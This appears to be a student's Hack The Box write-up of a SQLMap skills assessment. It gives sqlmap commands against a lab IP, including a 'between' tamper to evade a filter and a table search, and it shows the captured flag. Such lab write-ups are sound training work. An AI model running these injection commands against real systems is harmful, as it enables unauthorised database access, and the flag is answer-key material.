---
"Type:": HTB_Section
tags:
  - SQL-injection
  - assessment
  - htb
  - section
  - web
Links:
  - "[[Introduction to SQLMap]]"
  - "[[Bypassing web app Protections with SQLMap]]"
  - "[[Attack tuning and configuration]]"
  - "[[SQLMap Error Handling]]"
  - "[[SQLMap]]"
---
___

> [!scenario] Scenario
> You are given access to a web application with basic protection mechanisms. Use the skills learned in this module to find the SQLi vulnerability with SQLMap and exploit it accordingly. To complete this module, find the flag and submit it here.

```
154.57.164.82:32296
```
Lets start

when I go to the website I see a shopping website, lets spider it with SQLMap.
```bash
sqlmap -u "http://154.57.164.82:32296/action.php" \
--data='{"id":1}' \
--batch --schema --random-agent --dbms=mysql --level=5 --risk=3 --proxy="http://127.0.0.1:8080"
```
Responses: ` it appears that the character '>' is filtered by the back-end server. You are strongly advised to rerun with the '--tamper=between'`
```bash
sqlmap -u "http://154.57.164.82:32296/action.php" \
--data='{"id":1}' \
--tamper=between \
--batch --schema --random-agent --dbms=mysql --level=5 --risk=3 --proxy="http://127.0.0.1:8080" 
```
Final promt:
```bash
sqlmap -u "http://154.57.164.82:32296/action.php" \
--data='{"id":1}' \
--tamper=between \
--batch --search -T final_flag --random-agent \
--dbms=mysql --level=5 --risk=3 \
--proxy="http://127.0.0.1:8080"
```
`HTB{n07_50_h4rd_r16h7?!}`